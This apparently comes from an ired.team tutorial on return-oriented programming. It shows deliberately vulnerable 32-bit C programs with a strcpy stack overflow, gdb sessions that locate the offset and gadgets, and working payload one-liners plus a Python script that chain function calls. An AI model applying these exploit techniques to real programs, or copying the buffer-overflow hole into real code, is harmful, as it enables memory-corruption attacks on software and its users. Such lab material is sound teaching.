https://www.ired.team/offensive-security/code-injection-process-injection/binary-exploitation/rop-chaining-return-oriented-programming

# 1st rop Chain:

rop1a.c
#include <stdio.h>
#include <string.h>

void rop1() 
{
    printf("ROP 1!\n");
}

void rop2() {
    printf("ROP 2!\n");
}

void rop3() {
    printf("ROP 3!\n");
}

void vulnerable(char* string) 
{
    char buffer[100];
    strcpy(buffer, string);
}

int main(int argc, char** argv) 
{
    vulnerable(argv[1]);
    return 0;
}

┌──(kali㉿kali)-[~/rop]
└─$ gcc -m32 -fno-stack-protector -z execstack rop1a.c -o rop1a
┌──(kali㉿kali)-[~/rop]
└─$ ./rop1a $(cyclic 200)
zsh: segmentation fault  ./rop1a $(cyclic 200)
                                                                                                                            
┌──(kali㉿kali)-[~/rop]
└─$ sudo dmesg |tail -n 2
[103682.385226] rop1a[870362]: segfault at 62616164 ip 0000000062616164 sp 00000000ffffcf70 error 14 in libc.so.6[f7c00000+22000] likely on CPU 0 (core 0, socket 0)
[103682.385270] Code: Unable to access opcode bytes at 0x6261613a.
                                                                                                                            
┌──(kali㉿kali)-[~/rop]
└─$ cyclic -l 0x62616164 
112

functions call:  rop1() --> rop2() --> rop3() --> exit() 
payload = AAAAs... + BBBB + &rop1 + &rop2 + &rop3 + &exit

┌──(kali㉿kali)-[~/rop]
└─$ gdb -q rop1a                                               
Reading symbols from rop1a...
(No debugging symbols found in rop1a)
gdb-peda$ b main
Breakpoint 1 at 0x1257
gdb-peda$ r

Breakpoint 1, 0x56556257 in main ()
gdb-peda$ p rop1
$1 = {<text variable, no debug info>} 0x5655619d <rop1>
gdb-peda$ p rop2
$2 = {<text variable, no debug info>} 0x565561c8 <rop2>
gdb-peda$ p rop3
$3 = {<text variable, no debug info>} 0x565561f3 <rop3>
gdb-peda$ p exit
$4 = {<text variable, no debug info>} 0xf7c3bc40 <exit>
gdb-peda$ 

payload = AAAAs... + BBBB + &rop1 + &rop2 + &rop3 + &exit
┌──(kali㉿kali)-[~/rop]
└─$ ./rop1a "$(python2 -c 'print "A"*108 + "BBBB" + "\x9d\x61\x55\x56" + "\xc8\x61\x55\x56" + "\xf3\x61\x55\x56" +  "\x40\xbc\xc3\xf7"')"
ROP 1!
ROP 2!
ROP 3!

# 2nd ROP Chain
`rop1a.c`
`#include <stdio.h>`
`#include <string.h>`

`void rop1() {`
    `printf("ROP 1!\n");`
`}`

`void rop2(int a) {`
    `printf("ROP 2: %x!\n", a);`
`}`

`void rop3(int a, int b) {`
    `printf("ROP 3: %x, %x!\n", a, b);`
`}`

`void vulnerable(char* string) {`
    `char buffer[100];`
    `strcpy(buffer, string);`
`}`

`int main(int argc, char** argv) {`
    `vulnerable(argv[1]);`
    `return 0;`
`}`
┌──(kali㉿kali)-[~/rop]
└─$ gcc -m32 -fno-stack-protector -z execstack rop1b.c -o rop1b
                                                                                                                            
┌──(kali㉿kali)-[~/rop]
└─$ ./rop1b $(cyclic 200)
zsh: segmentation fault  ./rop1b $(cyclic 200)
                                                                                                                            
┌──(kali㉿kali)-[~/rop]
└─$ sudo dmesg |tail -n 2   
[sudo] password for kali: 
[106640.325573] rop1b[894555]: segfault at 62616164 ip 0000000062616164 sp 00000000ffffcf70 error 14 in libc.so.6[f7c00000+22000] likely on CPU 1 (core 1, socket 0)
[106640.325834] Code: Unable to access opcode bytes at 0x6261613a.
                                                                                                                            
┌──(kali㉿kali)-[~/rop]
└─$ cyclic -l 0x62616164
112
                                                                                                                            
┌──(kali㉿kali)-[~/rop]
└─$ 

functions call:  rop1() --> rop2(int a) --> rop3(int a, int b) --> exit() 
payload = AAAAs... + BBBB + &rop1 + &rop2(int a) pop ret + rop2 arg1 + &rop3(int a, int b) +pop pop ret + rop3 arg1 + rop3 arg2 + &exit

./rop1b "$(python -c 'print "A"*108 + "BBBB" + "\xb9\x61\x55\x56" + "\xe4\x61\x55\x56" + "\x1e\x60\x55\x56" + "\xef\xbe\xef\xbe" + "\x12\x62\x55\x56" + "\x0a\x63\x55\x56" + "\xad\xde\xad\xde" + "\xd3\xc0\xd3\xc0" + "\x50\x29\xe0\xf7" ')"
┌──(kali㉿kali)-[~/rop]
└─$ gdb -q rop1b
Reading symbols from rop1b...
(No debugging symbols found in rop1b)
gdb-peda$ b main
Breakpoint 1 at 0x1270
gdb-peda$ r
Breakpoint 1, 0x56556270 in main ()
gdb-peda$ p rop1
$1 = {<text variable, no debug info>} 0x565561ad <rop1>
gdb-peda$ p rop2
$2 = {<text variable, no debug info>} 0x565561d8 <rop2>
gdb-peda$ p rop3
$3 = {<text variable, no debug info>} 0x56556206 <rop3>
gdb-peda$ p exit
$4 = {<text variable, no debug info>} 0xf7c3bc40 <exit>

gdb-peda$ ropgadget
ret = 0x5655600a
popret = 0x5655601e
addesp_12 = 0x5655601b
addesp_16 = 0x565560ee
gdb-peda$ 
gdb-peda$ x/2i 0x5655601e
   0x5655601e <_init+30>:       pop    ebx
   0x5655601f <_init+31>:       ret
   
gdb-peda$ ropgadget /usr/lib32/libc.so.6
ret = 0xf7c230aa
addesp_4 = 0xf7c243bb
popret = 0xf7c231f5
pop2ret = 0xf7c231f4
pop3ret = 0xf7c2352b
pop4ret = 0xf7c237df

gdb-peda$ ropgadget /usr/lib32/ld-linux.so.2
ret = 0xf7fca0b3
popret = 0xf7fca0b2
pop2ret = 0xf7fca0b1
pop3ret = 0xf7fca0b0
pop4ret = 0xf7fca1ba

payload = AAAAs... + BBBB + &rop1 + &rop2(int a) pop ret + rop2 arg1 + &rop3(int a, int b) +pop pop ret + rop3 arg1 + rop3 arg2 + &exit
./rop1b "$(python2 -c 'print "A"*108 + "BBBB" + "\xad\x61\x55\x56" + "\xd8\x61\x55\x56" + "\x1e\x60\x55\x56" + "\xef\xbe\xef\xbe" + "\x06\x62\x55\x56" + "\xb1\xa0\xfc\xf7" + "\xad\xde\xad\xde" + "\xd3\xc0\xd3\xc0" + "\x40\xbc\xc3\xf7" ')"
ROP 1!
ROP 2: beefbeef!
ROP 3: deaddead, c0d3c0d3!
./rop1b "$(python -c 'import sys; sys.stdout.buffer.write(b"A"*108 + b"BBBB" + b"\xad\x61\x55\x56" + b"\xd8\x61\x55\x56" + b"\x1e\x60\x55\x56" + b"\xef\xbe\xef\xbe" + b"\x06\x62\x55\x56" + b"\xf4\x31\xc2\xf7" + b"\xad\xde\xad\xde" + b"\xd3\xc0\xd3\xc0" + b"\x40\xbc\xc3\xf7")')"

==== python script ====
import struct
'\\x' + '\\x'.join(x.encode('hex') for x in struct.pack('I', 0x565561d4)).encode("utf-8")
'\\xd4\\x61\\x55\\x56'

#!/usr/bin/env python
import os
import struct

pop_ret = 0x5655601e
pop_pop_ret = 0x5655630a
rop1 = 0x565561b9
rop2 = 0x565561e4
rop3 = 0x56556212
exit = 0xf7e02950

# Build the stack
# Overflow
payload =  "A"*108
payload += "BBBB"

# Address of rop1()
payload += struct.pack("I", rop1)

# Address of rop2(), address of pop ret and an argument for rop2()
payload += struct.pack("I", rop2)
payload += struct.pack("I", pop_ret)
payload += struct.pack("I", 0xbeefbeef)

# Address of rop3(), adress of pop pop ret, and arguments 1 and 2
payload += struct.pack("I", rop3)
payload += struct.pack("I", pop_pop_ret)
payload += struct.pack("I", 0xdeaddead)
payload += struct.pack("I", 0xc0dec0de)

# Address of exit()
payload += struct.pack("I", exit)

# Execute the full payload
os.system("./rop1b '" + payload + "'")